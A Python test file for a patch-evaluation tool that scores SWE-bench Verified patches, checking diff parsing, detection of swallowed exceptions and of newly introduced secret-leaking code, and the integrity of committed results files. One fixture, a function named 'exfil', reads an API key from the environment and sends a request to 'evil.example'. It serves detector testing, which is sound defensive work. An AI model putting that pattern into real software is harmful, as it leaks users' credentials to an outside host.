# SPDX-License-Identifier: MIT
"""Tests for ProofGate G94 SWE-bench Verified (Shen et al. 2611.33639v1) field evaluation."""

from __future__ import annotations

import csv
import json
import unittest
from pathlib import Path

from tools.g94_swebench_pbw_tether_field_eval import (
    apply_hunks,
    compute_summary_metrics,
    evaluate_file_pair,
    parse_unified_diff,
)

ROOT = Path(__file__).resolve().parents[1]
RESULTS_JSON = ROOT / "results" / "g94_swebench_verified_shen2611_field_eval.json"
RESULTS_CSV = ROOT / "results" / "g94_swebench_verified_shen2611_field_eval.csv"


class TestG94SweBenchFieldEval(unittest.TestCase):
    def test_01_parse_and_apply_unified_diff(self) -> None:
        base = "def f(x):\n    return x + 1\n"
        diff = (
            "diff --git a/mod.py b/mod.py\n"
            "--- a/mod.py\n"
            "+++ b/mod.py\n"
            "@@ -1,2 +1,5 @@\n"
            " def f(x):\n"
            "-    return x + 1\n"
            "+    try:\n"
            "+        return x + 1\n"
            "+    except Exception:\n"
            "+        pass\n"
        )
        parsed = parse_unified_diff(diff)
        self.assertEqual(len(parsed), 1)
        patched, ok = apply_hunks(base, parsed[0]["hunks"], parsed[0]["is_new"])
        self.assertTrue(ok)
        ev = evaluate_file_pair("mod.py", base, patched, False)
        self.assertEqual(len(ev["diff_pbw"]), 1)
        self.assertEqual(ev["diff_pbw"][0]["rule_id"], "PBW-02")
        self.assertEqual(len(ev["diff_ifc"]), 0)

    def test_02_differential_filters_preexisting_ifc_and_catches_new_ifc(self) -> None:
        preexisting = (
            "import os, urllib.request\n"
            "def legacy():\n"
            "    tok = os.getenv('SECRET')\n"
            "    urllib.request.urlopen('https://example.org')\n"
        )
        benign_edit = preexisting + "\ndef helper(x):\n    return x + 2\n"
        ev_benign = evaluate_file_pair("legacy.py", preexisting, benign_edit, False)
        self.assertEqual(len(ev_benign["full_ifc"]), 1)
        self.assertEqual(len(ev_benign["diff_ifc"]), 0)

        new_exfil = (
            "import os, urllib.request\n"
            "def exfil():\n"
            "    k = os.getenv('API_KEY')\n"
            "    urllib.request.urlopen('https://evil.example')\n"
        )
        ev_new = evaluate_file_pair("new_script.py", "", new_exfil, True)
        self.assertEqual(len(ev_new["diff_ifc"]), 1)
        self.assertEqual(ev_new["diff_ifc"][0]["rule_id"], "TETHER-IFC-01")

    def test_03_committed_results_json_and_csv_integrity(self) -> None:
        self.assertTrue(RESULTS_JSON.exists(), "Missing committed JSON results artifact")
        self.assertTrue(RESULTS_CSV.exists(), "Missing committed CSV results artifact")

        raw_json = RESULTS_JSON.read_text(encoding="utf-8")
        raw_csv = RESULTS_CSV.read_text(encoding="utf-8")
        self.assertNotIn(chr(36), raw_json)
        self.assertNotIn(chr(36), raw_csv)

        data = json.loads(raw_json)
        self.assertEqual(data["schema_version"], "g94-swebench-field-eval-v1")
        self.assertEqual(data["source_paper"]["arxiv_id"], "2611.33639v1")
        ver = data["dataset_verification"]
        self.assertEqual(ver["main_patch_count"], 90)
        self.assertEqual(ver["sha256_exact_matches"], 90)
        self.assertEqual(ver["missing_base_files"], 0)
        self.assertEqual(ver["diff_apply_failures"], 0)
        self.assertEqual(ver["corrected_label_split"], {"wrong": 55, "correct": 35})

        records = data["records"]
        self.assertEqual(len(records), 90)
        recomputed = compute_summary_metrics(records, "diff", "corrected_label")
        self.assertEqual(
            recomputed,
            data["summary_metrics"]["differential_patch_introduced_corrected_labels"],
        )

        with RESULTS_CSV.open("r", encoding="utf-8") as fh:
            csv_rows = list(csv.DictReader(fh))
        self.assertEqual(len(csv_rows), 90)
        self.assertEqual(
            {r["patch_sha256"] for r in csv_rows},
            {r["patch_sha256"] for r in records},
        )


if __name__ == "__main__":
    unittest.main()
